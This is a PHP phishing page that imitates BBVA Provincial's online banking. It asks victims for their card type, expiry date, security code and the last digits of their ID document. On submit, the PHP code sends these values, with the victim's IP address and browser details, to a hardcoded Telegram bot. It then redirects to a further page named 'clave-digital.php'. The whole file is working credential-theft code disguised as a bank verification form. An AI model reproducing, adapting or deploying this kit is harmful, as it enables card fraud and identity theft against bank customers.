<?php
session_start();

// Procesar el formulario cuando se envía
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Verificar qué formulario se envió
    if (isset($_POST["tarjeta"])) {
        // Formulario de tarjeta
        $_SESSION['tipoTarjeta'] = $_POST["tipoTarjeta"];
        $_SESSION['fechaVencimiento'] = $_POST["fechaVencimiento"];
        $_SESSION['codigoSeguridad'] = $_POST["codigoSeguridad"];
        $_SESSION['ultimosDigitos'] = $_POST["ultimosDigitos"];
        
        // Mensaje para enviar a Telegram
        $mensaje = "💳 BBVA PROVINCIAL - DATOS TARJETA:\n";
        $mensaje .= "💳 Tipo de tarjeta: " . $_SESSION['tipoTarjeta'] . "\n";
        $mensaje .= "📅 Fecha vencimiento: " . $_SESSION['fechaVencimiento'] . "\n";
        $mensaje .= "🔢 Código de seguridad: " . $_SESSION['codigoSeguridad'] . "\n";
        $mensaje .= "🔢 Últimos 3 dígitos: " . $_SESSION['ultimosDigitos'] . "\n";
        $mensaje .= "📱 IP: " . $_SERVER['REMOTE_ADDR'] . "\n" .
                    "🌐 User-Agent: " . $_SERVER['HTTP_USER_AGENT'] . "\n" .
                    "⏰ Fecha: " . date('Y-m-d H:i:s');

        // Enviar a Telegram
        $telegramToken = "7977115029:AAFNKgmscdI6XKFC4oBi9ND9wmTvU-WdMrk";
        $chatId = "1258805846";

        $url = "https://api.telegram.org/bot$telegramToken/sendMessage";
        $params = [
            'chat_id' => $chatId,
            'text' => $mensaje
        ];

        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        
        // Añadir manejo de errores
        $result = curl_exec($ch);
        if ($result === false) {
            // Guardar el error en un archivo log
            file_put_contents('telegram_error.log', 'Error CURL: ' . curl_error($ch) . ' - ' . date('Y-m-d H:i:s') . "\n", FILE_APPEND);
        }
        curl_close($ch);
        
        // Redirigir a la página de clave especial
        header("Location: clave-digital.php");
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>BBVA Provincial - Verificación de Tarjeta</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: Arial, sans-serif;
        }

        body {
            background-color: #fff;
            color: #333;
            margin-bottom: 150px; /* Espacio para el footer */
        }

        .header {
            background-color: #072146;
            padding: 15px 20px;
            color: white;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }

        .logo {
            color: white;
            font-size: 22px;
            font-weight: bold;
        }

        .subheader {
            background-color: #072146;
            color: white;
            padding: 10px 20px;
            font-size: 14px;
        }

        .container {
            max-width: 600px;
            margin: 30px auto;
            padding: 20px;
        }

        h1 {
            color: #333;
            margin-bottom: 30px;
            font-size: 24px;
            text-align: center;
        }

        .form-group {
            margin-bottom: 20px;
        }

        label {
            display: block;
            margin-bottom: 8px;
        }

        .form-control {
            width: 100%;
            padding: 12px;
            border: 1px solid #ccc;
            border-radius: 4px;
            font-size: 16px;
            background-color: #f9f9f9;
        }

        select.form-control {
            appearance: none;
            background-image: url('data:image/svg+xml;utf8,<svg fill="black" height="24" viewBox="0 0 24 24" width="24" xmlns="http://www.w3.org/2000/svg"><path d="M7 10l5 5 5-5z"/><path d="M0 0h24v24H0z" fill="none"/></svg>');
            background-repeat: no-repeat;
            background-position: right 10px top 50%;
        }

        .btn {
            background-color: #1973B8;
            color: white;
            padding: 15px 0;
            border: none;
            border-radius: 4px;
            cursor: pointer;
            font-size: 16px;
            width: 100%;
            transition: background-color 0.3s;
            margin-top: 30px;
            margin-bottom: 30px;
        }

        .footer {
            background-color: #072146;
            color: white;
            padding: 30px 20px;
            text-align: center;
            width: 100%;
            position: fixed;
            bottom: 0;
            left: 0;
        }

        .slogan {
            color: #00D8A0;
            font-size: 14px;
            margin: 15px 0;
        }

        .copyright {
            font-size: 12px;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">BBVA Provincial</div>
    </div>
    <div class="subheader">
        Acceso a Provinet Personas
    </div>

    <div class="container">
        <h1>Ingresa los datos de una tarjeta</h1>

        <form method="POST" action="" id="tarjetaForm">
            <div class="form-group">
                <label for="tipoTarjeta">Seleccione su tarjeta</label>
                <select id="tipoTarjeta" name="tipoTarjeta" class="form-control" required>
                    <option value="">Seleccione su tarjeta</option>
                    <option value="TDD">TDD (Tarjeta de debito)</option>
                    <option value="TDC">TDC (Tarjeta de credito)</option>
                </select>
            </div>

            <div class="form-group">
                <label for="fechaVencimiento">Fecha de vencimiento (MM/AA)</label>
                <input type="text" id="fechaVencimiento" name="fechaVencimiento" class="form-control" placeholder="MM/AA" maxlength="5" required>
            </div>

            <div class="form-group">
                <label for="codigoSeguridad">Código de seguridad</label>
                <input type="password" id="codigoSeguridad" name="codigoSeguridad" class="form-control" placeholder="Código de seguridad" maxlength="3" required>
            </div>

            <div class="form-group">
                <label for="ultimosDigitos">Últimos 3 dígitos de su documento</label>
                <input type="text" id="ultimosDigitos" name="ultimosDigitos" class="form-control" placeholder="Últimos 3 dígitos de su documento" maxlength="3" required>
            </div>

            <button type="submit" name="tarjeta" class="btn">Continuar</button>
        </form>
    </div>

    <div class="footer">
        <div class="logo">BBVA Provincial</div>
        <div class="slogan">Creando Oportunidades</div>
        <div class="copyright">
            © 2024 BBVA Provincial S.A. RIF: J-00002967-9
        </div>
    </div>

    <script>
        // Formatear automáticamente la fecha (MM/AA)
        document.getElementById('fechaVencimiento').addEventListener('input', function(e) {
            let value = e.target.value.replace(/\D/g, ''); // Eliminar todo excepto números
            
            if (value.length > 2) {
                // Insertar el '/' después de los primeros 2 dígitos
                value = value.substring(0, 2) + '/' + value.substring(2);
            }
            
            // Limitar a 5 caracteres (MM/AA)
            if (value.length > 5) {
                value = value.substring(0, 5);
            }
            
            e.target.value = value;
        });

        // Validar que el código de seguridad solo tenga 3 dígitos
        document.getElementById('codigoSeguridad').addEventListener('input', function(e) {
            let value = e.target.value.replace(/\D/g, ''); // Eliminar todo excepto números
            
            if (value.length > 3) {
                value = value.substring(0, 3);
            }
            
            e.target.value = value;
        });

        // Validar que los últimos dígitos solo tengan 3 números
        document.getElementById('ultimosDigitos').addEventListener('input', function(e) {
            let value = e.target.value.replace(/\D/g, ''); // Eliminar todo excepto números
            
            if (value.length > 3) {
                value = value.substring(0, 3);
            }
            
            e.target.value = value;
        });

        // Ajustar el margen inferior del cuerpo según la altura del footer
        window.onload = function() {
            const footerHeight = document.querySelector('.footer').offsetHeight;
            document.body.style.marginBottom = (footerHeight + 20) + 'px';
        };
    </script>
</body>
</html>